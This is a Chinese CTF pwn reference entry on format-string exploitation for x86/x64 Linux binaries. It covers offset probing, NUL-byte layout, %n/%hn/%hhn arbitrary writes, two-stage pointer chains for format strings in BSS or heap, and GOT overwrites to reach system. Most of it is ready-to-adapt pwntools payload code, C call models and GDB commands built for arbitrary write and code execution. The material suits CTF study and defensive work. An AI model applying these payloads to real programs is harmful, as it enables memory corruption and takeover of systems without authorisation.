---
id: fmtstr-x86-x64-and-non-stack
title: "格式化字符串：x86/x64 偏移实测、NUL 布局与非栈二级指针写"
category: 02-Pwn
subcategory: format-string
summary: "覆盖 32/64 位偏移测量、空字节限制及 BSS/堆上二级指针链任意写。"
glibc_versions: ["any (fortify/_FORTIFY_SOURCE behavior varies)"]
arch: [amd64, i386]
platform: [linux]
primitives: [format-string, arbitrary-read, arbitrary-write]
provides: [memory-leak, arbitrary-write, code-execution]
mitigations_bypass: [aslr, pie, nx, canary-leak]
reliability: medium
verified_on: []
tags: [format-string, fmtstr, positional-args, percent-n, hhn, bss, heap, pointer-chain, null-byte, got-overwrite]
sources:
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/fmtstr/fmtstr-exploit.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/format-strings/README.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/format-string.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

当程序把用户输入直接作为 `printf`/`fprintf`/`sprintf`/`snprintf`/`syslog` 的格式串参数时，`%p`、`%s`、`%n` 会按调用约定读取不存在的可变参数。第一步是确认输入到达格式串（输出 `%p.%p` 出现地址）、确认依赖的 libc 类型（glibc/musl）以及是否启用了 `_FORTIFY_SOURCE`/`__printf_chk`（可能拒绝 `%n` 或位置参数）。

| ABI | 可变参数 1–5（或 1–3） | 后续可变参数 | 内联地址放置 | 备注 |
|---|---|---|---|---|
| x86-64 SysV | rsi, rdx, rcx, r8, r9 | 从调用者栈（`overflow_arg_area`）取 | 通常 8 字节槽；格式串填充到 8 字节边界后追加 `p64(addr)` | 首个栈参数是第 6 个可变参数，但缓冲区实际出现在第几号要实测 |
| i386 SysV | 全部在栈上 | 栈上连续 4 字节槽 | 4 字节槽；填充到 4 字节边界后追加 `p32(addr)` | 第 1 个可变参数位于 `[esp+4]`，不要套 x64 寄存器规则 |
| ARM32/AArch64 | 由 AAPCS 寄存器传参 | 按各自 ABI 溢出到栈 | 视 ABI 和数据布局 | 本文代码以 x86/x64 为主，跨架构先核对 ABI |

| 格式 | 写入宽度 | 参数要求 | 关键点 |
|---|---:|---|---|
| `%hhn` | 1 字节 | `char *` | 逐字节写，最适合改地址/函数指针；只写低 8 位 |
| `%hn` | 2 字节 | `short *` | 改同映射内低 16 位指针常用；可减少输出量 |
| `%n` | 4 字节 | `int *` | 写到 32 位；64 位目标的高 32 位保持原值 |
| `%lln` | 8 字节 | `long long *` | 一次写 64 位但需输出巨大计数值，较少实用 |
| `%<n>$...` | — | 第 n 个可变参数 | `n` 从 1 开始；若前面的格式参数已被 glibc 预扫描，位置参数值会被缓存 |

**偏移实测**：不要使用“x64 永远是 6、x86 永远是 7”的口诀；栈帧、`-O` 级别、argv/env 和环境变量都会改变偏移。用一串不同位置参数探测，找到输入缓冲区中 marker 出现的参数号：

```python
from pwn import *
io = process("./vuln")
for i in range(1, 61):
    io.sendlineafter(b"> ", f"%{i}$p".encode())
    line = io.recvline(timeout=0.3)
    log.info("%d: %s", i, line)
# 或在开头放 marker: marker + b"." + f"%{i}$p"；在输出中寻找 marker 的小端 qword 值
# 若 marker 位于第 n 号参数，偏移 P 字节后的地址对应参数 n + P//字长（P 需对齐）
```

64 位地址 memory 形如低 6 字节非零、最高 2 字节为 `0x00`（典型用户空间 `0x000055...`/`0x00007f...`）。若输入走 `gets`/`scanf("%s")`/`strcpy`，追加的 8 字节地址会在第一个 `0x00` 处截断，所以：优先把目标地址放在输入的**末尾**、用 6 字节部分地址（若接口允许）、或换用 `read`/`fread` 长度输入。用 `sendline` 发送二进制时，传输层可带 NUL，但目标端的字符串函数仍可能截断；判断依据是目标读取 API，不是 pwntools。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **泄露**：`%p` 读栈/寄存器残值以找 canary、PIE、libc、栈、堆地址；`%n$s` 把第 n 个参数当作指针读取以 NUL 结尾的字符串。任意读需要目标地址出现在某个可变参数里；若缓冲区不在栈上，先看是否有栈参数指向该缓冲区或指向堆对象。`%s` 遇到不可读地址会崩溃，先用有效地址或 `%p` 确认。
2. **任意写**：`%n` 写入的是“目前已经输出的字符数”。可用 `%<width>c` 或 `%<width>d` 填充到目标值（宽度里不要混入计数字符）；在同一 `printf` 中按目标字节的低到高顺序安排写入地址和宽度，注意 16 位/8 位回绕。`fmtstr_payload(offset, {addr: value}, write_size="byte"/"short")` 可自动构造，但要给它正确的 **首个内联参数号** 与可选 `numbwritten`。
3. **位置参数与缓存**：glibc 处理 `%2$n` 这类位置参数时可能在开始输出前读取/缓存参数；不要依赖“先 `%1$n` 改了某个指针参数，再在本轮用 `%2$n` 读改后的指针”。要利用改指针后的效果，应让下一次 `printf`/下一次请求重新取参数。非位置 `%n` 会按顺序消费参数，但参数本身仍是调用时传入的值。
4. **64 位 NUL 排布**：已经把地址放在格式字符串末尾时，每个地址占 8 字节槽；若地址间插入不足 8 字节，后续 `%hhn` 的参数号会错位。使用 `flat({...})` 或先把格式串 `ljust` 到地址槽边界。写入 64 位指针值通常按字节三次到六次 `%hhn` 完成（常见地址低 3 字节足以指向目标），不要用 `%n` 假设高 32 位会自动清零。
5. **BSS/堆上格式串的困境**：如果用户格式串放在 `.bss`/堆，而不是当前线程栈，**不能**把目标地址直接追加到格式串末尾冒充栈参数；它不在参数区。需要找栈中指向可控内存的参数（记为 `A`），或使用全局/堆对象的**指针字段**做二级链。典型两步：第一步 `printf(fmt1, &slot)` 用 `%1$hn` 把 `slot` 的低 16 位改成目标地址（前提目标与旧指针高 bytes 相同或已泄露高 bytes）；第二步程序用更新后的 `slot` 作为参数调用格式函数，`printf(fmt2, slot)`，此时 `%1$hn`/`%1$hhn` 就写到目标。若一次只能改 2 字节，就对每一字节重复该过程，或先用 `%s`/`%p` 泄露 `slot` 原值以便构造完整新指针。
6. **BSS 缓冲区的另一条路线**：如果存在“栈参数指向保存 RBP 的槽”这类指针且函数以 `leave; ret` 返回，可用 `%n/%hn` 把 saved RBP 改为 `.bss` 地址，待函数尾声把栈迁到 BSS 上的 ROP/数据。该路线依赖帧指针可用、BSS 地址已知及 NX/CET 条件；没有“指向 saved RBP 的指针参数”时仍要先另找任意写入口。
7. **目标选择**：Partial RELRO 可写 GOT（如 `printf@got`→`system`，之后下一次 `printf("/bin/sh")` 需注意参数）；Full RELRO 时 GOT 只读，看向 `.fini_array`、C++ vtable、堆回调、或版本相关的可变钩子（例如 `__free_hook` 在 glibc 2.34 已移除）。`__stack_chk_fail@got`、`exit@got`、`printf@got` 等必须确认在写入后确实会被调用。
8. **Fortify**：`__printf_chk`/`__sprintf_chk` 可能在编译期或运行期拒绝 `%n` 与位置参数，过滤规则也会阻止 `%`。先用 `objdump`/GDB 看调用的是 `printf` 还是 `__printf_chk`，再决定利用路径；不要因为本地小样例可写就假定远程同样可写。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**通用 x64 泄露/任意写骨架**：

```python
from pwn import *
context.binary = elf = ELF("./vuln", checksec=False)
io = process("./vuln")

# 1) 自动/手工确定内联参数偏移；FmtStr 适合“每次请求一个参数”的交互
def send_fmt(p):
    io.sendline(p)
    return io.recvuntil(b"\n", timeout=0.5)

OFF = 6  # 以实际 marker 探测结果替换
# 任意写：例如将 GOT 项改为目标地址；write_size 可按地址可写宽度选择
target = elf.got["printf"]
value  = elf.plt["system"]  # 示例；若目标为 libc 地址，先泄露 libc 再计算
payload = fmtstr_payload(OFF, {target: value}, write_size="byte")
io.sendline(payload)
```

**BSS/堆格式串的二级指针链示意（服务端/测试桩需提供这两个调用点）**：

```c
/* 教学用最小调用模型：fmt 在堆/BSS，slot 是指针字段 */
struct ctx { char fmt[256]; char *slot; };
static struct ctx *g = ...;       /* g->slot 指向一个可控缓冲或相邻对象 */

void req1(void) {                 /* fmt1 可被覆盖为 %...c%1$hn */
    printf(g->fmt, &g->slot);     /* 可变参数 1 = g->slot 的地址 */
}
void req2(void) {                 /* 下一次请求：可变参数 1 = g->slot 的新值 */
    printf(g->fmt, g->slot);
}
```

对应的两阶段改指针思路（`TARGET` 为最终要写的地址，`LOW16` 为其低 16 位）：

```python
# 阶段 1：把 g->slot 的低 16 位改成 TARGET 的低 16 位
# 仅当 g->slot 与 TARGET 的高位一致，或已泄露并构造出同一高位时成立
fmt1 = b"%" + str(TARGET & 0xffff).encode() + b"c%1$hn"
io.sendline(fmt1)                 # 应用需把输入放入 g->fmt，并调用 req1()

# 阶段 2：现在 req2 的 param1 = TARGET；用一次或多次 %hhn 写目标内容
# 若 req2 的 fmt 可控，可在这里构造宽度 + %1$hhn；每次只写一个字节，
# 通过再次 req1 改 g->slot 的低字节指向 TARGET+1、TARGET+2...
write_byte = SOME_VALUE & 0xff
fmt2 = b"%" + str(write_byte).encode() + b"c%1$hhn"
io.sendline(fmt2)                 # 应用调用 req2()，写 TARGET[0]
```

阶段 2 的宽度要计算“本轮已输出字符数”；若 `fmt2` 前面还有字面量，先从目标计数中扣除。若程序每次重连才调用一次 `req1/req2`，或 `g` 每次重新分配，指针链失效：需要把两阶段放在同一进程的连续请求里，并保持 `g` 不变。堆地址未知时，先通过栈残值/`%p` 泄露堆指针；无泄露时只能做同映射内低字节/低 2 字节部分覆盖，命中率取决于 ASLR 与目标所在页。

**GDB 检查偏移与写入效果**：

```gdb
b printf
c
p/x $rsi
p/x $rdx
x/20gx $rsp
# x64：在 printf 入口用 $rsi..$r9 看前 5 个可变参数；$rsp+8 起是后续栈参数
# 观察保存 RBP/返回地址与源缓冲区的相对位置，再与探测到的参数号对照
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 偏移每次或本地/远程不同 | 栈帧、环境变量、argv、优化级别或 stdin/stdout 缓冲不同；只按“6/7”口诀操作 | 用 `%1$p`…`%60$p` 重新测量；固定运行环境；用 marker 同时测内联地址参数号，不把泄露参数的编号直接当写参数号 |
| `%n` 无效、程序报格式错误或终止 | `_FORTIFY_SOURCE`/`__printf_chk` 禁止 `%n`；过滤规则去掉 `%`；目标地址不可写（Full RELRO/只读页） | 反汇编确认调用的 printf 变体；换用无 `%` 绕过（如 `%%%n` 仅在特定过滤逻辑下有效）或换漏洞目标；`checksec`/`readelf` 确认 RELRO 与可写目标 |
| 64 位写后地址变成乱码或崩溃 | 地址被 `gets`/字符串函数截断；地址槽未按 8 字节对齐；`%n` 未写高 32 位；目标值字节序安排错误 | 用 `read`/长度输入；把地址放末尾并按 8 字节布局；按小端低字节到高字节写 3 次 `%hhn`；用 GDB `x/gx target` 核对 |
| BSS/堆二级链在阶段 2 写到了错误地址 | 修改后的指针没被下一次调用重新取参；只改低 2 字节但高地址不匹配；每次请求重新分配 `g` | 检查两次 `printf` 的实参来源；泄露旧指针或选同一 64K 页内目标；确认对象生命周期与请求顺序，必要时让阶段 1/2 在同一连接中完成 |
| 覆盖 GOT 后没有拿到 shell | Full RELRO 使 GOT 只读；覆盖的符号之后不再被调用；`system` 参数不是命令字符串；libc 版本偏移不对 | 选择写入后确实会调用的函数；换 `.fini_array`/回调；让下一次调用首参指向 `"/bin/sh"`；用题目 libc 或泄露值重算偏移并检查栈对齐/原型 |
